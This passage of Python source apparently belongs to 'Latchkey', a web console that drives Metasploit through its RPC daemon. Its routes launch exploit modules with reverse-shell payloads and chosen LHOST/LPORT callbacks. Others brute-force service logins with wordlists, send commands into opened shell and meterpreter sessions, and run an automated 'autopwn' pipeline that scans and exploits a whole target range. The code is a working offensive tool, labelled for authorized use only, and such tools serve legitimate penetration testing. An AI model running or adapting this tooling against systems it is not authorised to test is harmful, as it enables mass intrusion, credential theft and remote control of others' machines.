    ip = (body.get("ip") or "").strip()
    module = (body.get("module") or "").strip()
    port = int(body.get("port") or 0)
    payload = (body.get("payload") or "").strip()
    options = body.get("options") or {}
    rank = (body.get("rank") or "").strip()
    if not ip or not module:
        return JSON({"error": "ip and module required"}, 400)
    if not APP.run.has_host(ip):
        APP.run.add_host(ip)
    job = APP.new_job("fire", f"fire {module} @ {ip}:{port or '?'}")
    threading.Thread(target=_fire_worker,
                     args=(job, ip, module, port, payload, options, rank),
                     daemon=True).start()
    return JSON({"ok": True, "job": job.dict()})


def _fire_worker(job, ip, module, port, payload, options, rank):
    run, msf = APP.run, APP.msf
    try:
        host = run.host_copy(ip) or (run.add_host(ip) or run.host_copy(ip))
        if not any(c.module == module and c.port == port for c in host.candidates):
            src = "auxiliary" if module.startswith("auxiliary/") else "msf"
            run.add_candidate(ip, Candidate(module=module, port=port, rank=rank,
                                            source=src))
            host = run.host_copy(ip)
        _maybe_attacking(ip)
        if module.startswith("auxiliary/"):
            session, status, detail = _run_aux_module(ip, module, port)
        elif payload or options:
            session, status, detail = _manual_fire(host, ip, module, port,
                                                    payload, options)
        else:
            cand = Candidate(module=module, port=port, rank=rank, source="msf")
            session, status, detail = msf.fire(cand, host, ip, port)
            if session is not None:
                run.add_session(ip, session)
        run.update_candidate_fire(ip, module, status, detail)
        if status == "session" or session is not None:
            _finalize_host(ip)
        st = "done" if status in ("session", "access") else \
             ("error" if status == "error" else "done")
        APP.finish_job(job, st, f"{status}: {detail}")
    except Exception as e:
        logger.exception("fire worker failed")
        APP.finish_job(job, "error", str(e))
    finally:
        APP.tick()


def _run_aux_module(ip, module, port):
    host = APP.run.host_copy(ip)
    svc_name = next((s.name for s in host.services if s.port == port), "")
    cand = Candidate(module=module, port=port,
                     source="auxiliary" if module.startswith("auxiliary/")
                     else "unauth")
    access, detail = APP.msf.run_auxiliary(cand, ip, port, svc_name)
    for acc in access:
        APP.run.add_access(ip, acc)
    return None, ("access" if access else "no_access"), detail


def _manual_fire(host, ip, module, port, payload_name, options):
    """Fire an exploit with a hand-picked payload and/or custom options. Mirrors
    the engine's _fire_once option/LHOST/LPORT handling and reuses the client's
    LPORT pool and session matcher, but keeps any session it opens."""
    msf = APP.msf
    cl = msf._client
    lport = msf._lport_acquire()
    if lport is None:
        return None, "blocked", "LPORT pool exhausted"
    job_id = None
    try:
        exploit = cl.modules.use("exploit", _strip_type(module))
        payloads = [payload_name] if payload_name else _select_payloads(exploit, module, host)
        if not payloads:
            return None, "blocked", "no compatible payload"
        payload = cl.modules.use("payload", payloads[0])
        lhost = msf.cfg.lhost or _lhost_for_target(ip)
        if not lhost:
            return None, "blocked", "could not derive LHOST"
        _set_opt(exploit, "RHOSTS", ip)
        _set_opt(exploit, "RHOST", ip)
        if port:
            _set_opt(exploit, "RPORT", int(port))
        _set_opt(payload, "LHOST", lhost)
        _set_opt(payload, "LPORT", int(lport))
        if "SRVHOST" in exploit.options:
            _set_opt(exploit, "SRVHOST", lhost)
        bad = []
        for k, v in (options or {}).items():
            if k in ("RHOSTS", "RHOST", "RPORT", "LHOST", "LPORT"):
                continue
            if k == "TARGET":
                try:
                    exploit.target = int(v)
                    continue
                except Exception:
                    pass
            if not _set_opt(exploit, k, v) and not _set_opt(payload, k, v):
                bad.append(k)
        if bad:
            logger.info("manual fire %s: ignored options not on module: %s",
                        module, ", ".join(bad))
        # Advanced options are filled from the module's own default by MSF at
        # execute time (msfrpc reports them missing with no readable default), so
        # they must not block here — execute is the real gate. Mirrors the engine's
        # _fire_once, so a manual fire behaves like autopwn (e.g. CheckModule on
        # java_rmi_server is advanced and must not block the fire).
        supplied = set(payload.runoptions)
        advanced = msf._advanced_options(exploit)
        outstanding = [o for o in exploit.missing_required
                       if o not in supplied and o not in advanced]
        if outstanding:
            return None, "blocked", "unset required: " + ", ".join(sorted(outstanding))
        APP.on_activity("fire", f"execute {module} payload={payloads[0]} "
                                f"LHOST={lhost} LPORT={lport} @ {ip}")
        try:
            before = set(cl.sessions.list.keys())
        except Exception:
            before = set()
        result = exploit.execute(payload=payload)
        if not isinstance(result, dict) or not result.get("uuid"):
            err = ""
            if isinstance(result, dict):
                err = result.get("error_message") or result.get("error_string") or ""
            return None, "blocked", err or "execute returned no uuid"
        job_id = result.get("job_id")
        matched = msf._await_session(result.get("uuid"), msf.cfg.exploit_timeout,
                                     rhost=ip, lport=lport, before=before,
                                     module=module)
        if matched is None:
            return None, "no_session", "fired, no session within timeout"
        sid, sdict = matched
        session = _mk_session(sid, module, payloads[0], port,
                              str(sdict.get("info") or sdict.get("desc") or ""))
        APP.run.add_session(ip, session)
        return session, "session", f"session {sid} ({payloads[0]})"
    except Exception as e:
        logger.warning("manual fire error %s on %s: %s", module, ip, e)
        return None, "error", f"fire error: {e}"
    finally:
        if job_id is not None:
            try:
                cl.jobs.stop(str(job_id))
            except Exception:
                pass
        msf._lport_release(lport)


def _mk_session(sid, module, payload, port, info):
    from state import Session
    return Session(session_id=str(sid), module=module, payload=payload,
                   port=port, info=info)


def _set_opt(mod, key, val):
    try:
        if key not in set(mod.options):
            return False
        mod[key] = val
        return True
    except Exception as e:
        logger.debug("option %s=%r rejected: %s", key, val, e)
        return False


# ===========================================================================
# Routes - brute
# ===========================================================================

@route("POST", r"/api/brute")
def r_brute(req):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    body = req.json()
    ip = (body.get("ip") or "").strip()
    port = int(body.get("port") or 0)
    service = (body.get("service") or "").strip()
    module = (body.get("module") or "").strip() or login_module_for(service, port)
    if not ip or not module:
        return JSON({"error": "ip and a login module required (none maps to "
                              "this service)"}, 400)
    user_file = (body.get("user_file") or "").strip()
    pass_file = (body.get("pass_file") or "").strip()
    job = APP.new_job("brute", f"brute {module} @ {ip}:{port}")
    threading.Thread(target=_brute_worker,
                     args=(job, ip, port, service, module, user_file, pass_file),
                     daemon=True).start()
    return JSON({"ok": True, "job": job.dict()})


def _brute_worker(job, ip, port, service, module, user_file, pass_file):
    try:
        if not (user_file and pass_file):
            u, p = APP.resolve_wordlists()
            user_file = user_file or u
            pass_file = pass_file or p
        if not APP.run.has_host(ip):
            APP.run.add_host(ip)
        _maybe_attacking(ip)
        creds, sessions = APP.msf.brute_service(service, module, ip, port,
                                                user_file, pass_file)
        for c in creds:
            APP.run.add_credential(ip, c)
        for s in sessions:
            APP.run.add_session(ip, s)
        if creds or sessions:
            _finalize_host(ip)
        APP.finish_job(job, "done",
                       f"{len(creds)} credential(s), {len(sessions)} session(s)")
    except Exception as e:
        logger.exception("brute worker failed")
        APP.finish_job(job, "error", str(e))
    finally:
        APP.tick()


# ===========================================================================
# Routes - sessions
# ===========================================================================

@route("GET", r"/api/sessions")
def r_sessions(req):
    if not _engine_ready():
        return JSON({"sessions": []})
    try:
        raw = APP.msf.session_list()
    except Exception as e:
        return JSON({"error": str(e)}, 500)
    out = []
    for sid, meta in raw.items():
        peer = str(meta.get("tunnel_peer") or "")
        ip = (meta.get("session_host") or meta.get("target_host")
              or (peer.rsplit(":", 1)[0] if ":" in peer else peer))
        out.append({
            "session_id": str(sid), "type": str(meta.get("type", "")),
            "ip": str(ip or ""), "module": meta.get("via_exploit") or "",
            "payload": (meta.get("via_payload") or "").replace("payload/", ""),
            "info": str(meta.get("info", "")),
        })
    out.sort(key=lambda s: _int_or(s["session_id"]))
    return JSON({"sessions": out})


@route("POST", r"/api/session/(?P<sid>[^/]+)/read")
def r_sess_read(req, sid):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    with APP.session_lock(sid):
        handle, stype = APP.msf.session_handle(sid)
        if handle is None:
            return JSON({"error": f"session {sid} not attachable "
                                  f"(type {stype or 'unknown'})", "type": stype}, 400)
        try:
            out = "" if stype == "meterpreter" else _shell_read(handle)
        except Exception as e:
            return JSON({"error": str(e)}, 500)
    return JSON({"type": stype, "data": out})


@route("POST", r"/api/session/(?P<sid>[^/]+)/write")
def r_sess_write(req, sid):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    cmd = req.json().get("cmd", "")
    with APP.session_lock(sid):
        handle, stype = APP.msf.session_handle(sid)
        if handle is None:
            return JSON({"error": f"session {sid} not attachable "
                                  f"(type {stype or 'unknown'})"}, 400)
        try:
            if stype == "meterpreter":
                out = handle.run_with_output(cmd + "\n", ["\n"])
            else:
                handle.write(cmd + "\n")
                time.sleep(0.4)
                out = _shell_read(handle)
        except Exception as e:
            return JSON({"error": str(e)}, 500)
    return JSON({"type": stype, "data": out})


@route("POST", r"/api/session/(?P<sid>[^/]+)/stop")
def r_sess_stop(req, sid):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    try:
        ok = APP.msf.session_stop(sid)
    except Exception as e:
        return JSON({"error": str(e)}, 500)
    APP.tick()
    return JSON({"ok": ok})


# ===========================================================================
# Routes - autopwn
# ===========================================================================

@route("POST", r"/api/autopwn/start")
def r_autopwn_start(req):
    if not _engine_ready():
        return JSON({"error": "engine not connected"}, 409)
    with APP.lock:
        if APP.autopwn_thread is not None and APP.autopwn_thread.is_alive():
            return JSON({"error": "an autopwn run is already in progress"}, 409)
    body = req.json()
    scope = (body.get("scope") or "").strip()
    if not scope:
        return JSON({"error": "scope required"}, 400)
    try:
        targets = _expand_scope(scope)
    except Exception as e:
        return JSON({"error": f"bad scope: {e}"}, 400)
    if not targets:
        return JSON({"error": "scope expanded to no targets"}, 400)
    opts = {
        "stop_at_first_session": bool(body.get("stop_at_first_session", False)),
        "min_rank": (body.get("min_rank") or "good"),
        "full_ports": bool(body.get("full_ports", True)),
        "mincvss": float(body.get("mincvss", 7.0)),
    }
    job = APP.new_job("autopwn", f"autopwn {scope} ({len(targets)} host(s))")
    t = threading.Thread(target=_autopwn_worker, args=(job, targets, opts),
                         daemon=True)
    with APP.lock:
        APP.autopwn_thread = t
    t.start()
    return JSON({"ok": True, "job": job.dict(), "targets": len(targets)})


def _autopwn_worker(job, targets, opts):
    """Drive the real Orchestrator against a dedicated RunState that becomes the
    console's active model. Uses its own MsfClient/Scanner/MsfdManager so its
    teardown (which logs the client out and may stop msfrpcd) never touches the
    console's engine; msfd autostart is off so it attaches to the daemon the
    console already started and never kills it. The shared FirewallManager is
    reused so disable/restore is coordinated with the console."""
    os.environ.setdefault(_REEXEC_SENTINEL, "1")
    from orchestrator import Orchestrator, OrchestratorConfig
    prev_run = APP.run
    run = RunState(mode="autopwn", checkpoint_path="vapt_run_checkpoint.json",
                   findings_path="vapt_findings.json")
    run.add_hosts(targets)
    APP.run = run
    APP.tick()
    scfg = ScanConfig(nmap_path=APP.scfg.nmap_path,
                      full_ports=opts["full_ports"], mincvss=opts["mincvss"])
    scanner = Scanner(scfg, on_activity=APP.on_activity)
    mcfg = MsfConfig.from_env(host=APP.mcfg.host, port=APP.mcfg.port,
                              password=APP.mcfg.password, ssl=APP.mcfg.ssl,
                              rank_floor=RANK_VALUES.get(opts["min_rank"], 400))
    client = MsfClient(mcfg, on_activity=APP.on_activity)
    msfd = MsfdManager(host=mcfg.host, port=mcfg.port, password=mcfg.password,
                       ssl=mcfg.ssl, username=mcfg.username, autostart=False)
    try:
        client.connect()
    except MsfUnavailable as e:
        APP.finish_job(job, "error", f"msfrpcd connect failed: {e}")
        APP.run = prev_run
        return
    ocfg = OrchestratorConfig(
        stop_at_first_session=opts["stop_at_first_session"], keep_msfrpcd=True)
    orch = Orchestrator(run, scanner, client, APP.fw, msfd, ocfg)
    with APP.lock:
        APP.autopwn_orch = orch
    try:
        orch.run_pipeline(display=None)
        s = run.stats()
        APP.finish_job(job, "done",
                       f"{s.compromised} compromised, {s.sessions} session(s), "
                       f"{s.credentials} cred(s), {s.access} access")
    except Exception as e:
        logger.exception("autopwn run failed")
        APP.finish_job(job, "error", str(e))
    finally:
        try:
            client.close()
        except Exception:
            pass
        with APP.lock:
            APP.autopwn_orch = None
        APP.tick()


@route("POST", r"/api/autopwn/stop")
def r_autopwn_stop(req):
    with APP.lock:
        orch = APP.autopwn_orch
    if orch is None:
        return JSON({"ok": False, "message": "no autopwn run in progress"})
    try:
        orch._stop.set()
        APP.on_activity("phase", "autopwn stop requested; draining safely")
    except Exception as e:
        return JSON({"ok": False, "message": str(e)}, 500)
    return JSON({"ok": True, "message": "stop requested; teardown will restore "
                                        "the firewall and flush findings"})


# ===========================================================================
# Small helpers used by the routes.
# ===========================================================================

def _is_wsl():
    """True on WSL1/WSL2 (Microsoft kernel). Used to default msfrpcd's bind to
    0.0.0.0, since WSL mirrored networking won't reach a 127.0.0.1-only bind."""
    try:
        with open("/proc/sys/kernel/osrelease") as f:
            s = f.read().lower()
        return "microsoft" in s or "wsl" in s
    except OSError:
        return False


def _iface_ipv4_cidrs():
    """[(iface, 'A.B.C.D/len')] for each configured IPv4, from `ip -o -4 addr`."""
    out = []
    try:
        r = subprocess.run(["ip", "-o", "-4", "addr", "show"],
                           stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
                           stderr=subprocess.DEVNULL, timeout=5, text=True)
        for line in r.stdout.splitlines():
            p = line.split()
            if len(p) >= 4 and "inet" in p:
                out.append((p[1], p[p.index("inet") + 1]))
    except (OSError, subprocess.SubprocessError):
        pass
    return out


def _lhost_for_target(target):
    """LHOST to advertise for a reverse callback from `target`.

    1) Directly-connected subnet match: the local interface IP whose network
       contains the target. This is ground truth for a reverse callback and is
       immune to routing-table source quirks (WSL mirrored networking, or
       Tailscale-installed routes, can otherwise report a /32 Tailscale address
       as the preferred source for every destination).
    2) else the kernel route source via `ip route get`.
    3) else the engine's UDP-connect source probe.
    A Tailscale /32 only matches its own exact host in step 1, so it is never
    chosen for a LAN target - only when the route genuinely runs over it."""
    try:
        import ipaddress
        tip = ipaddress.ip_address(target)
        for _iface, cidr in _iface_ipv4_cidrs():
            try:
                iface = ipaddress.ip_interface(cidr)
            except ValueError:
                continue
            if iface.network.is_loopback or iface.network.is_link_local:
                continue
            if tip.version == iface.ip.version and tip in iface.network:
                return str(iface.ip)
    except ValueError:
        pass
    try:
        r = subprocess.run(["ip", "-o", "route", "get", target],
                           stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
                           stderr=subprocess.DEVNULL, timeout=5, text=True)
        m = re.search(r"\bsrc\s+([0-9a-fA-F.:]+)", r.stdout)
        if m:
            return m.group(1)
    except (OSError, subprocess.SubprocessError):
        pass
    return _lhost_for(target)


# Make every fire path route-aware. The engine's fire()/retest_fire() and the
# autopwn pipeline resolve the module-global _lhost_for at call time, so patching
# it here fixes LHOST selection for manual fires and autopwn alike.
msf._lhost_for = _lhost_for_target


def _rpc_connect_host():
    """Address the RPC client should connect to. 127.0.0.1 normally; under WSL
    mirrored networking a loopback connect does not reach a locally-bound
    listener, so return a real interface IP instead - preferring a private LAN
    address (RFC1918) and skipping the Tailscale CGNAT /32, which won't hairpin.
    msfrpcd is bound to 0.0.0.0 under WSL, so any of these addresses reaches it."""
    if not _is_wsl():
        return "127.0.0.1"
    import ipaddress
    pairs = [(i, a) for i, a in _iface_ipv4s() if not a.startswith("127.")]
    cgnat = ipaddress.ip_network("100.64.0.0/10")
    for _, a in pairs:
        try:
            ip = ipaddress.ip_address(a)
            if ip.is_private and ip not in cgnat:
                return a
        except ValueError:
            continue
    return pairs[0][1] if pairs else "127.0.0.1"


def _engine_ready():
    return APP is not None and APP.connected and APP.msf is not None


def _maybe_attacking(ip):
    try:
        if APP.run.get_state(ip) == HostState.ANALYZED:
            APP.run.transition(ip, HostState.ATTACKING)
    except Exception:
        pass


def _finalize_host(ip):
    try:
        host = APP.run.host_copy(ip)
        if host and host.is_compromised and host.state not in TERMINAL_STATES:
            if host.state == HostState.ANALYZED:
                APP.run.transition(ip, HostState.ATTACKING)
            APP.run.transition(ip, HostState.COMPROMISED)
    except Exception:
        pass


def _expand_scope(scope):
    os.environ.setdefault(_REEXEC_SENTINEL, "1")
    from orchestrator import expand_targets
    specs = [s for s in scope.replace(",", " ").split() if s]
    return expand_targets(specs, max_hosts=70000)


def _rank_num(rank):
    if isinstance(rank, (int, float)):
        return int(rank)
    return RANK_VALUES.get(str(rank).strip().lower(), 0)


def _entry_cves(entry):
    out = []
    for r in entry.get("references") or entry.get("refs") or []:
        try:
            if str(r[0]).upper() == "CVE":
                out.append("CVE-" + str(r[1]))
        except Exception:
            continue
    return out


def _info_refs(info):
    if not isinstance(info, dict):
        return []
    out = []
    for r in info.get("references") or []:
        try:
            out.append(f"{r[0]}-{r[1]}")
        except Exception:
            continue
    return out[:30]


def _int_or(s, default=0):
    try:
        return int(s)
    except (TypeError, ValueError):
        return default


def _ip_sort_key(ip):
    try:
        import ipaddress
        return (0, int(ipaddress.ip_address(ip)))
    except ValueError:
        return (1, ip)


def _iface_ipv4s():
    """[(iface, ipv4)] for every configured IPv4, loopback included. Parses
    `ip -o -4 addr show`, falling back to `ifconfig`. Empty on failure."""
    out = []
    try:
        r = subprocess.run(["ip", "-o", "-4", "addr", "show"],
                           stdin=subprocess.DEVNULL, stdout=subprocess.PIPE,
                           stderr=subprocess.DEVNULL, timeout=5, text=True)
        for line in r.stdout.splitlines():
            p = line.split()
            if len(p) >= 4 and "inet" in p:
                out.append((p[1], p[p.index("inet") + 1].split("/")[0]))
        if out:
            return out
    except (OSError, subprocess.SubprocessError):
        pass
    try:
        r = subprocess.run(["ifconfig"], stdin=subprocess.DEVNULL,
                           stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                           timeout=5, text=True)
        cur = None
        for line in r.stdout.splitlines():
            if line and not line[0].isspace():
                cur = line.split(":")[0].split()[0]
            m = re.search(r"inet (?:addr:)?(\d+\.\d+\.\d+\.\d+)", line)
            if m and cur:
                out.append((cur, m.group(1)))
    except (OSError, subprocess.SubprocessError):
        pass
    return out


def _detect_bind_ip():
    """Pick the address to bind and advertise. Prefers the Tailscale address so
    the printed link works from a laptop/tablet on the tailnet with no tunnel and
    no LAN exposure; then the first non-loopback interface; then loopback.
    Returns (ip, how) where how is 'tailscale', 'interface <name>', or 'loopback'.

    Tailscale is detected authoritatively via the `tailscale` CLI (handles a node
    whose tailnet address rides a normally-named interface, e.g. eth0), then by an
    interface named tailscale*, then by an address in the 100.64.0.0/10 CGNAT range
    Tailscale assigns."""
    import ipaddress
    import shutil
    if shutil.which("tailscale"):
        try:
            r = subprocess.run(["tailscale", "ip", "-4"], stdin=subprocess.DEVNULL,
                               stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
                               timeout=5, text=True)
            for tok in r.stdout.split():
                try:
                    ipaddress.ip_address(tok.strip())
                    return tok.strip(), "tailscale"
                except ValueError:
                    continue
        except (OSError, subprocess.SubprocessError):
            pass
    pairs = [(i, a) for i, a in _iface_ipv4s() if not a.startswith("127.")]
    for i, a in pairs:
        if i.startswith("tailscale"):
            return a, "tailscale"
    cgnat = ipaddress.ip_network("100.64.0.0/10")
    for i, a in pairs:
        try:
            if ipaddress.ip_address(a) in cgnat:
                return a, "tailscale"
        except ValueError:
            continue
    if pairs:
        return pairs[0][1], "interface " + pairs[0][0]
    return "127.0.0.1", "loopback"


# ===========================================================================
# Entry point.
# ===========================================================================

def _parse_args(argv):
    p = argparse.ArgumentParser(
        prog="latchkey-webgui",
        description="Browser control console for the Latchkey engine "
                    "(authorized use only)")
    p.add_argument("--host", default=None,
                   help="address to bind the web console. Default auto: the "
                        "Tailscale interface if present, else the first "
                        "non-loopback interface, else 127.0.0.1. Pass an explicit "
                        "address (e.g. 127.0.0.1 or 0.0.0.0) to override.")
    p.add_argument("--port", type=int, default=8777,
                   help="web console port (default 8777)")
    p.add_argument("--token", default="",
                   help="bearer token for the console; a random one is generated "
                        "when omitted (required unless --no-token)")
    p.add_argument("--no-token", action="store_true",
                   help="disable the token gate (only safe on a loopback bind)")
    p.add_argument("--msf-host", default=None,
                   help="address the RPC client connects to (default 127.0.0.1; "
                        "under WSL, a local LAN IP, since mirrored networking can't "
                        "reach 127.0.0.1)")
    p.add_argument("--msf-port", type=int, default=55553)
    p.add_argument("--msf-pass", default=None, help="else MSF_RPC_PASS / config")
    p.add_argument("--msf-user", default=None,
                   help="OS user to run an autostarted msfrpcd as "
                        "(default: the sudo-invoking user; not the RPC login name)")
    p.add_argument("--msf-bind", default=None,
                   help="address msfrpcd binds its listener to (-a). Default: "
                        "--msf-host, or 0.0.0.0 when WSL is detected (WSL mirrored "
                        "networking can't reach a 127.0.0.1-only bind). The RPC "
                        "client still connects to --msf-host.")
    ssl = p.add_mutually_exclusive_group()
    ssl.add_argument("--msf-ssl", dest="msf_ssl", action="store_true", default=True)
    ssl.add_argument("--no-msf-ssl", dest="msf_ssl", action="store_false")
    p.add_argument("--msfrpcd-path", default="msfrpcd")
    p.add_argument("--no-msf-autostart", action="store_true",
                   help="attach to an already-running msfrpcd")
    p.add_argument("--nmap-path", default="nmap")
    p.add_argument("--no-autoconnect", action="store_true",
                   help="do not autostart/connect msfrpcd at launch; wait for the "
                        "console's Connect button instead")
    p.add_argument("--venv-dir", default=DEFAULT_VENV_DIR)
    p.add_argument("--no-venv", action="store_true")
    p.add_argument("-v", "--verbose", action="store_true")
    return p.parse_args(argv)


def main(argv=None):
    global APP, _TOKEN
    args = _parse_args(argv or sys.argv[1:])
    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(levelname)s %(name)s: %(message)s")

    if hasattr(os, "geteuid") and os.geteuid() != 0:
        logger.warning("not running as root: nmap SYN scan, the firewall toggle, "
                       "and reverse listeners will fail. Re-run with sudo.")

    _TOKEN = "" if args.no_token else (args.token or secrets.token_urlsafe(16))

    # RPC login username stays the engine default ("msf" / MSF_RPC_USER); it is
    # NOT the OS drop-user (args.msf_user), which goes only to resolve_run_as.
    # Connect host: explicit --msf-host wins; otherwise 127.0.0.1, or a LAN IP
    # under WSL where loopback can't reach the listener.
    msf_host = args.msf_host or _rpc_connect_host()
    if args.msf_host is None and msf_host != "127.0.0.1":
        logger.info("WSL detected; RPC client will connect to %s:%d "
                    "(127.0.0.1 is unreachable under mirrored networking)",
                    msf_host, args.msf_port)
    mcfg = MsfConfig.from_env(host=msf_host, port=args.msf_port,
                              password=args.msf_pass, ssl=args.msf_ssl)
    scfg = ScanConfig(nmap_path=args.nmap_path)
    APP = AppState(mcfg, scfg, args)

    def _heartbeat():
        while True:
            time.sleep(2.0)
            try:
                APP.tick()
            except Exception:
                pass
    threading.Thread(target=_heartbeat, name="heartbeat", daemon=True).start()

    # Autostart + connect msfrpcd in the background so the page serves immediately
    # and the engine comes up without a click. The dot flips green when the RPC
    # handshake completes (first msfrpcd boot loads the whole framework, ~30-60s).
    if not args.no_autoconnect:
        def _autoconnect():
            ok, msg = APP.connect_engine()
            logger.info("engine autoconnect: %s", msg)
            APP.tick()
        threading.Thread(target=_autoconnect, name="autoconnect",
                         daemon=True).start()

    # Resolve the bind address: an explicit --host wins; otherwise auto-detect,
    # preferring the Tailscale interface so the printed link just works.
    if args.host in (None, "", "auto"):
        bind_host, how = _detect_bind_ip()
    else:
        bind_host, how = args.host, "explicit"
    link_host = bind_host if bind_host != "0.0.0.0" else _detect_bind_ip()[0]
    url = f"http://{link_host}:{args.port}/" + (f"?token={_TOKEN}" if _TOKEN else "")
    banner = f"\n  {TOOL} web console {VERSION}\n  open: {url}\n"
    if how == "tailscale":
        banner += "  (bound to the Tailscale interface; reachable from your tailnet only)\n"
    elif how.startswith("interface"):
        banner += f"  (bound to {how}; token-gated, plain HTTP — trusted networks only)\n"
    elif bind_host == "127.0.0.1" or how == "loopback":
        banner += ("  (loopback only; remote via  "
                   f"ssh -L {args.port}:127.0.0.1:{args.port} user@thisbox )\n")
    if not _TOKEN and bind_host != "127.0.0.1":
        banner += "  WARNING: reachable off-loopback with no token gate.\n"
    print(banner, file=sys.stderr)

    httpd = ThreadingHTTPServer((bind_host, args.port), Handler)
    httpd.daemon_threads = True
    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\nshutting down", file=sys.stderr)
    finally:
        httpd.server_close()


if __name__ == "__main__":
    main()
